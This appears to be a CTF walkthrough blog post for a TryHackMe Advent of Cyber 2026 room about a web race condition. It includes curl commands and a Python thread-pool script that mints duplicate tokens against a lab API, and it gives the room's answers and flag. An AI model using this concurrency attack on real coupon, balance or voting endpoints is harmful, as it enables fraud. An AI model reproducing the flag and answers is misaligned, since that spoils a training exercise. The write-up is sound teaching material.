---
title: "TryHackMe Last Cookie Standing: Web Race Condition (AoC 2026)"
date: 2026-12-13T14:32:00+05:30
lastmod: 2026-12-13T14:32:00+05:30
author: Animesh Roy
avatar: /img/avatar.jpeg
authorlink: https://anir0y.in
featureimage: img/thm-cookie/00-thumbnail.png

categories:
  - TryHackMe

tags:
  - tryhackme
  - thm
  - rooms
  - Advent of Cyber 2026
  - race condition
  - TOCTOU
  - web security
  - concurrency
  - API security

draft: false
description: "TryHackMe Last Cookie Standing (Advent of Cyber 2026 Day 12): exploit a web race condition with concurrent POST requests to mint duplicate investigation tokens."
---

| <script src="https://tryhackme.com/badge/434937"></script>| <a class="twitter-follow-button" href="https://twitter.com/anir0y" data-size="large"> Follow @anir0y<a>|
|---|---|
|Last Cookie Standing |![Last Cookie Standing room icon](https://cdn-images.tryhackme.com/room-icons/5f5ed9259575d24307292950-1795454622453)|

Last Cookie Standing is Day 12 of TryHackMe's Advent of Cyber 2026, and it is the first room of the event where timing, not a payload, is the weapon. After the IDOR in [Next Door Neighbour](/post/thm-room-idor-aoc2026/) and the login bypass in [Let Myself In](/post/thm-room-sqli-letmyself-in-aoc2026/), the GET Bandits move on to a subtler bug: a **race condition** in the Wareville Incident Review Portal that lets a single report hand out as many investigation tokens as you can request at once.

Unlike the recent static-site days, this one is a real box. The connection card starts a Flask target VM, and TryHackMe pushes you to use the AttackBox because the attack needs ten HTTP requests fired at the same instant, which is awkward from a browser and trivial from a short Python script. Everything below runs from the AttackBox against the lab target.

## Task 1: Introduction

The opening task is the story: Wareville's streets are quiet, the SOC Hall is lit, and the GET Bandits are working through the town's web apps endpoint by endpoint. The portal that catches McSkidy's eye is an AI-assisted incident reviewer that classifies each report and recommends whether a temporary investigation token should be issued.

The single prompt here is a **No answer needed** acknowledgement that the lab machine has started. I started both the target VM and the AttackBox from the connection card, waited for the target IP to appear in the Active machines panel, and clicked **Check** to move on.

## Task 2: Race Conditions

### The theory, answered from the brief

The task walks through the classic cookie analogy: two elves both ask "is the cookie available?", both get told "yes" because neither claim has been recorded yet, and both walk away thinking they won the same single cookie. That is the whole bug.

- **What type of vulnerability can happen when multiple requests interact with the same resource at nearly the same time?** The answer is a **Race condition** (the mask `**** *********` is a 4 then 9 letter split, which rules in `Race condition` exactly).
- **What makes a race condition possible when several requests reach the same resource before the backend updates its state?** The brief says it directly: "the timing between them can allow an action that should happen only once to occur multiple times." The answer is **timing**.
- **How many investigation tokens should one report generate?** Exactly **one**.
- **What HTTP method is used to issue the token?** The endpoint is hit with **POST**.
- **Is the AI classifier the root cause of this vulnerability?** **nay**. The classifier only recommends; the backend is supposed to enforce the one-token rule and fails to do so under concurrency. The AI is advisory, not the control that broke.

### Confirming the control works sequentially

Before racing anything, it helps to prove the portal behaves correctly when requests arrive one after another. The backend exposes a small JSON API on report `12`:

- `POST /api/reset` restores the report to its clean, unprocessed state
- `POST /api/reports/12/issue-token` issues a token
- `GET /api/reports/12` returns the current report state

Reset, then issue a token twice in a row. The first call succeeds; the second is correctly rejected because the report already has a token.

```bash
curl -s -X POST http://MACHINE_IP/api/reset | python3 -m json.tool
curl -s -X POST http://MACHINE_IP/api/reports/12/issue-token | python3 -m json.tool
curl -s -X POST http://MACHINE_IP/api/reports/12/issue-token | python3 -m json.tool
```

![Sequential baseline: the first token is issued, the second request is rejected with token already issued](/img/thm-cookie/01-baseline-sequential.png)

So the one-token-per-report rule exists. The problem is that it runs as three separate steps (check whether a token exists, generate the token, mark the report processed) and nothing makes those steps atomic. That gap is the race window.

{{< ad >}}

### Winning the race

The fix for sequential safety does nothing against concurrency. If ten requests all pass the "does a token exist yet?" check before any of them writes the result back, all ten proceed to generate a token. This is the classic check-then-act, or TOCTOU (time-of-check to time-of-use), flaw.

The room suggests a Python thread pool, which is the simplest way to fire the requests close enough together to land inside the window. This is the `race.py` I ran from the AttackBox:

```python
import concurrent.futures
import requests

URL = "http://MACHINE_IP/api/reports/12/issue-token"
RESET = "http://MACHINE_IP/api/reset"

  # restore the report to a clean, unprocessed state
requests.post(RESET, timeout=10)

def issue(_):
    return requests.post(URL, timeout=10).json()

  # fire ten POSTs at the same endpoint concurrently
with concurrent.futures.ThreadPoolExecutor(max_workers=10) as ex:
    results = list(ex.map(issue, range(10)))

ok = [r for r in results if r.get("status") == "success"]
print("requests sent      :", len(results))
print("tokens issued (200):", len(ok))
for r in ok:
    print("   ->", r["token"])

  # read the report back: duplicate tokens means the race landed
state = requests.get("http://MACHINE_IP/api/reports/12", timeout=10).json()
print("token_count        :", state["token_count"])
print("race_confirmed     :", state["race_condition_confirmed"])
print("FLAG               :", state["flag"])
```

Running it returns ten distinct `INV-12-xxxxxx` tokens for the one report, flips `race_condition_confirmed` to `true`, and the portal reveals the flag once more than one token exists for the same report.

![Race exploit: ten concurrent POSTs all succeed, token_count is 10, and the flag is revealed](/img/thm-cookie/02-race-exploit.png)

- **What flag is revealed after you generate multiple investigation tokens for the same report?** **`THM{one_token_too_many}`**

The flag name is the lesson in four words: the second token should never have existed.

## Task 3: The Race Is Over

The closing task is a wrap-up with a single **No answer needed** prompt and the event's standard recommendations (Web Application Basics and OWASP Juice Shop for more web practice). The key takeaway the room states is the one worth keeping: AI can recommend an action, but the backend has to enforce security rules consistently, including when several requests arrive at the same instant. Clicking **Check** marked the room complete.

## Takeaways

- **A check and an act that are not atomic are a bug waiting for load.** The portal's logic was correct read top to bottom, yet ten simultaneous requests all passed the same check before any write committed. On a real target the same shape shows up in coupon redemption, gift-card balance spend, "one vote per user", withdrawal limits, and invite acceptance. The test is always the same: reset to a single-use state and fire the action concurrently rather than one at a time.
- **Do not blame the recommender for the control that failed.** The room deliberately puts an AI classifier in front of the vulnerable endpoint to bait you into calling it the root cause. The classifier is advisory; the server-side token logic is the security boundary, and it is the only thing that needed to be atomic. When you triage a finding, name the component that actually enforces the rule, not the one that merely suggests it.

Room solved 100%: 3 tasks, 8 answers.
